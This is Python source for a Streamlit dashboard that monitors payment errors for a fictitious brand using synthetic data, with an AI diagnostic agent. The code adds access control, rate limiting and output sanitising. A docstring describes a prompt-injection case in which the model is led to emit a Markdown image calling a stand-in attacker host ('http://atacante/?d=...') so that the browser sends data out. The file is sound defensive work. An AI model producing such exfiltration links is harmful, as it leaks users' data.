# -*- coding: utf-8 -*-
import os
import re
import sys
import hmac
import time
import sqlite3
from pathlib import Path
from datetime import datetime

import pandas as pd
import streamlit as st
import matplotlib.pyplot as plt
import seaborn as sns

# Importar funciones del agente (paquete src)
sys.path.append(os.path.join(os.path.dirname(__file__), 'src'))
from agent import obtener_metricas_db, ejecutar_diagnostico_agente

# Configuración de página de Streamlit
st.set_page_config(
    page_title="PagosMX — AI Bug Monitoring Agent",
    page_icon="🤖",
    layout="wide",
    initial_sidebar_state="expanded"
)

# Ruta de la base de datos (relativa al proyecto, sin rutas absolutas de usuario)
PROJECT_ROOT = Path(__file__).resolve().parent
DB_PATH = os.environ.get("DB_PATH", str(PROJECT_ROOT / "data" / "bugs_prediction.db"))

# Límites para mitigar abuso de la API (denial-of-wallet)
MAX_DIAGNOSTICOS_POR_SESION = 5
COOLDOWN_SEGUNDOS = 30


# ==========================================
# CONTROL DE ACCESO
# ==========================================
def _password_configurada():
    """Obtiene la contraseña de la app desde st.secrets o variable de entorno."""
    try:
        if "APP_PASSWORD" in st.secrets:
            return st.secrets["APP_PASSWORD"]
    except Exception:
        # st.secrets puede no existir si no hay archivo de secrets; no es un error.
        pass
    return os.environ.get("APP_PASSWORD")


def verificar_acceso():
    """Bloquea el dashboard tras una contraseña si está configurada.

    - Si hay APP_PASSWORD configurada: exige login (comparación en tiempo constante).
    - Si NO hay contraseña: permite acceso en modo demo local, con aviso visible.
      NUNCA despliegues a internet sin configurar APP_PASSWORD.
    """
    password_real = _password_configurada()

    if not password_real:
        st.sidebar.warning(
            "🔓 Authentication disabled (local demo mode). "
            "Set APP_PASSWORD before exposing the app to the internet."
        )
        return True

    if st.session_state.get("autenticado"):
        return True

    st.title("🔒 Restricted access")
    ingresada = st.text_input("Password", type="password")
    if st.button("Sign in"):
        if hmac.compare_digest(str(ingresada), str(password_real)):
            st.session_state["autenticado"] = True
            st.rerun()
        else:
            st.error("Incorrect password.")
    st.stop()


def puede_ejecutar_diagnostico():
    """Aplica rate limiting por sesión sobre el botón de diagnóstico."""
    usos = st.session_state.get("usos_diagnostico", 0)
    ultimo = st.session_state.get("ultimo_diagnostico_ts", 0.0)
    ahora = time.time()

    if usos >= MAX_DIAGNOSTICOS_POR_SESION:
        return False, "You have reached the diagnostics limit for this session."
    if ahora - ultimo < COOLDOWN_SEGUNDOS:
        restante = int(COOLDOWN_SEGUNDOS - (ahora - ultimo))
        return False, f"Please wait {restante}s before running another diagnosis."
    return True, ""


def registrar_uso_diagnostico():
    st.session_state["usos_diagnostico"] = st.session_state.get("usos_diagnostico", 0) + 1
    st.session_state["ultimo_diagnostico_ts"] = time.time()


def neutralizar_markdown_peligroso(texto):
    """Evita exfiltración de datos vía la salida del LLM.

    Si una inyección lograra que el modelo devolviera una imagen Markdown
    (![alt](http://atacante/?d=...)), el navegador haría la petición al
    renderizar. Aquí eliminamos imágenes y convertimos enlaces en texto plano,
    preservando tablas, negritas y encabezados del reporte.
    """
    if not isinstance(texto, str):
        return ""
    # Elimina imágenes Markdown ![alt](url) por completo.
    texto = re.sub(r"!\[[^\]]*\]\([^)]*\)", "[imagen eliminada]", texto)
    # Convierte enlaces [texto](url) en solo el texto (no clicable hacia fuera).
    texto = re.sub(r"\[([^\]]+)\]\((?:https?:|data:|javascript:)[^)]*\)", r"\1", texto)
    return texto


# Estilo personalizado para un diseño premium
st.markdown("""
<style>
    .main { background-color: #f7f9fc; font-family: 'Inter', sans-serif; }
    h1, h2, h3 { color: #2D3277; font-weight: 700; }
    .metric-card {
        background-color: #ffffff; border-radius: 12px; padding: 20px;
        box-shadow: 0 4px 6px rgba(0,0,0,0.05); border-left: 5px solid #2D3277;
        margin-bottom: 20px;
    }
    .metric-card.error { border-left: 5px solid #E31837; }
    .metric-card-title {
        font-size: 0.9rem; color: #6b7280; text-transform: uppercase;
        letter-spacing: 0.05em; margin-bottom: 5px;
    }
    .metric-card-value { font-size: 1.8rem; font-weight: 800; color: #111827; }
    .stButton>button {
        background-color: #2D3277; color: white; border-radius: 8px;
        font-weight: bold; padding: 10px 24px; border: none; transition: all 0.3s;
    }
    .stButton>button:hover {
        background-color: #E31837; color: white;
        box-shadow: 0 4px 12px rgba(227, 24, 55, 0.3);
    }
</style>
""", unsafe_allow_html=True)


def cargar_datos_graficos():
    """Carga los datos necesarios para las visualizaciones del Dashboard."""
    # Conexión de solo lectura.
    conn = sqlite3.connect(f"file:{DB_PATH}?mode=ro", uri=True)
    df_compras = pd.read_sql("SELECT fecha_compra, status_compra, monto_compra, plataforma FROM DB_Compras", conn, parse_dates=["fecha_compra"])
    df_errores = pd.read_sql("SELECT fecha_hora, plataforma, version_app, codigo_error, monto_en_error FROM DB_errores", conn, parse_dates=["fecha_hora"])
    df_cx = pd.read_sql("SELECT motivo_contacto, csat, costo_interacción, canal_contacto FROM DB_Contacto_CX", conn)
    conn.close()
    return df_compras, df_errores, df_cx


# ==========================================
# GATE DE ACCESO (antes de renderizar nada sensible)
# ==========================================
verificar_acceso()

# ==========================================
# BARRA LATERAL (SIDEBAR)
# ==========================================
st.sidebar.markdown("""
<div style="text-align: center; margin-bottom: 20px;">
    <h2 style="color: #009EE3; font-weight: bold;">🤝 PagosMX</h2>
</div>
""", unsafe_allow_html=True)
st.sidebar.markdown("---")
st.sidebar.header("Agent Configuration")

gemini_key = st.sidebar.text_input(
    "Gemini API Key (Google Gen AI)", type="password",
    help="Enter your Gemini API key to enable the agent. It is not stored on disk."
)
if gemini_key:
    # .strip() evita errores por espacios o saltos de línea al copiar/pegar la key.
    st.session_state["gemini_api_key"] = gemini_key.strip()

st.sidebar.markdown("""
### About the Agent
This **AI Agent** monitors payment reliability. It analyzes temporal and technical
patterns to uncover SSL errors before they impact operations.
""")
st.sidebar.info("💡 **Tip:** The bug pattern recurs cyclically every 90 days due to an SSL certificate expiration.")

# ==========================================
# CUERPO PRINCIPAL (DASHBOARD)
# ==========================================
st.title("🤖 Intelligent Failure Monitoring — PagosMX")
st.markdown("Production Incident Diagnostics & Analysis Platform (2025 Transactions)")
st.caption("ℹ️ PagosMX is a fictitious brand. All data is **artificially generated** with Faker; it does not correspond to any real person, company, or database.")
st.markdown("---")

if not os.path.exists(DB_PATH):
    st.error("⚠️ Database not found. Please run the data generation scripts first.")
    st.stop()

try:
    df_compras, df_errores, df_cx = cargar_datos_graficos()
except Exception:
    st.error("Unable to load the data. Please check the database configuration.")
    st.stop()

# 1. TARJETAS DE MÉTRICAS (KPIs)
col1, col2, col3, col4 = st.columns(4)

total_ventas = df_compras[df_compras['status_compra'] == 'Completada']['monto_compra'].sum()
monto_perdido = df_errores['monto_en_error'].sum()
tasa_fallas = (len(df_errores) / len(df_compras)) * 100 if len(df_compras) else 0
total_tickets = len(df_cx[df_cx['motivo_contacto'] == 'Error de pago'])
costo_cx_bug = df_cx[df_cx['motivo_contacto'] == 'Error de pago']['costo_interacción'].sum()

with col1:
    st.markdown(f"""
    <div class="metric-card">
        <div class="metric-card-title">Transaction Volume</div>
        <div class="metric-card-value">{len(df_compras):,}</div>
        <span style='color:green;font-size:0.85rem;'>✅ Full Year 2025</span>
    </div>
    """, unsafe_allow_html=True)

with col2:
    st.markdown(f"""
    <div class="metric-card error">
        <div class="metric-card-title">Technical Errors Detected</div>
        <div class="metric-card-value" style="color: #E31837;">{len(df_errores)}</div>
        <span style='color:#E31837;font-size:0.85rem;'>⚠️ Rate: {tasa_fallas:.3f}%</span>
    </div>
    """, unsafe_allow_html=True)

with col3:
    st.markdown(f"""
    <div class="metric-card error">
        <div class="metric-card-title">Revenue at Risk (Failed)</div>
        <div class="metric-card-value" style="color: #E31837;">${monto_perdido:,.2f} MXN</div>
        <span style='color:#6b7280;font-size:0.85rem;'>Direct Checkout Loss</span>
    </div>
    """, unsafe_allow_html=True)

with col4:
    st.markdown(f"""
    <div class="metric-card">
        <div class="metric-card-title">CX & Support Cost (Bugs)</div>
        <div class="metric-card-value">${costo_cx_bug:,.2f} USD</div>
        <span style='color:#6b7280;font-size:0.85rem;'>{total_tickets} Tickets generated</span>
    </div>
    """, unsafe_allow_html=True)

# 2. SECCIONES DEL DASHBOARD: GRÁFICOS Y AGENTE
tab1, tab2 = st.tabs(["📊 Data & Incident Visualization", "🤖 AI Diagnostic Agent"])

with tab1:
    st.subheader("Visual Analysis of Error Behavior")
    st.markdown("### Technical Error Trend (Time Series)")
    df_err_dia = df_errores.groupby(df_errores["fecha_hora"].dt.date).size().reset_index(name="conteo")

    fig, ax = plt.subplots(figsize=(15, 4.5))
    sns.lineplot(data=df_err_dia, x="fecha_hora", y="conteo", marker="o", color="#E31837", linewidth=2.5, ax=ax)
    fechas_bug = [datetime(2025, 1, 1).date(), datetime(2025, 4, 1).date(), datetime(2025, 7, 1).date(), datetime(2025, 10, 1).date()]
    for f in fechas_bug:
        ax.axvline(f, color="#2D3277", linestyle="--", alpha=0.7, label="SSL Expiration Cycle (90 days)" if f == fechas_bug[0] else "")
        ax.text(f, ax.get_ylim()[1]*0.8, " SSL Expires", color="#2D3277", fontsize=9, fontweight='bold')
    ax.set_title("Technical Error Spikes at PagosMX (2025)", fontsize=14, color="#2D3277", fontweight="bold")
    ax.set_xlabel("Transaction Date", fontsize=11)
    ax.set_ylabel("Number of Errors", fontsize=11)
    ax.legend(loc="upper right")
    plt.tight_layout()
    st.pyplot(fig)

    st.markdown("""
    💡 **Chart Interpretation:** Four **massive payment-error spikes** appear with an exact spacing of **90 days**. The failure behavior is cyclical and predictable.
    """)

    st.markdown("---")
    col_g1, col_g2 = st.columns(2)
    with col_g1:
        st.markdown("### Errors by Mobile Platform")
        fig2, ax2 = plt.subplots(figsize=(8, 5))
        sns.countplot(data=df_errores, x="plataforma", palette=["#E31837", "#2D3277"], hue="plataforma", legend=False, ax=ax2)
        ax2.set_title("Distribution of Failed Transactions", fontsize=12, fontweight="bold", color="#2D3277")
        ax2.set_xlabel("Platform")
        ax2.set_ylabel("Error Frequency")
        st.pyplot(fig2)
    with col_g2:
        st.markdown("### Android Errors by App Version")
        df_android = df_errores[df_errores["plataforma"] == "Android"]
        fig3, ax3 = plt.subplots(figsize=(8, 5))
        if len(df_android) > 0:
            sns.countplot(data=df_android, x="version_app", color="#FFE600", ax=ax3)
        ax3.set_title("Android Errors by Application Version", fontsize=12, fontweight="bold", color="#2D3277")
        ax3.set_xlabel("App Version")
        ax3.set_ylabel("Error Frequency")
        st.pyplot(fig3)

    st.markdown("---")
    col_g3, col_g4 = st.columns(2)
    with col_g3:
        st.markdown("### iOS Errors by App Version")
        df_ios = df_errores[df_errores["plataforma"] == "iOS"]
        fig4, ax4 = plt.subplots(figsize=(8, 5))
        if len(df_ios) > 0:
            sns.countplot(data=df_ios, x="version_app", palette="Reds", hue="version_app", legend=False, ax=ax4)
        ax4.set_title("iOS Errors by Application Version", fontsize=12, fontweight="bold", color="#2D3277")
        ax4.set_xlabel("App Version")
        ax4.set_ylabel("Error Frequency")
        st.pyplot(fig4)
    with col_g4:
        st.markdown("### Bug Impact on Customer Satisfaction (CSAT)")
        fig5, ax5 = plt.subplots(figsize=(8, 5))
        sns.barplot(data=df_cx, x="motivo_contacto", y="csat", hue="motivo_contacto", palette="coolwarm", estimator="mean", errorbar=None, ax=ax5)
        ax5.set_title("Average Customer Satisfaction (CSAT) by Channel/Reason", fontsize=12, fontweight="bold", color="#2D3277")
        ax5.set_xlabel("Contact Reason")
        ax5.set_ylabel("Average CSAT (1-5)")
        plt.xticks(rotation=45, ha='right')
        st.pyplot(fig5)

with tab2:
    st.subheader("🤖 AI-Powered Incident Diagnosis")
    st.markdown("Click the button below to let the AI Agent analyze the metrics autonomously.")

    if not st.session_state.get("gemini_api_key") and not os.environ.get("GEMINI_API_KEY"):
        st.warning("⚠️ **Missing API key:** Enter your **Gemini API Key** in the sidebar to activate the Agent.")
    else:
        if st.button("🚀 Run Agent Diagnosis"):
            permitido, motivo = puede_ejecutar_diagnostico()
            if not permitido:
                st.warning(f"⏳ {motivo}")
            else:
                with st.spinner("The AI Agent is analyzing the data..."):
                    try:
                        registrar_uso_diagnostico()
                        contexto_db = obtener_metricas_db()
                        api_key_segura = st.session_state.get("gemini_api_key")
                        reporte_agente = ejecutar_diagnostico_agente(contexto_db, api_key=api_key_segura)
                        st.success("✅ Diagnosis completed successfully!")
                        st.markdown("---")
                        # Neutraliza posibles vectores de exfiltración en la salida del LLM.
                        st.markdown(neutralizar_markdown_peligroso(reporte_agente))
                        st.markdown("---")
                    except Exception:
                        # No exponemos la traza/el detalle del error al usuario final.
                        st.error("An error occurred while processing the diagnosis. Please try again later.")
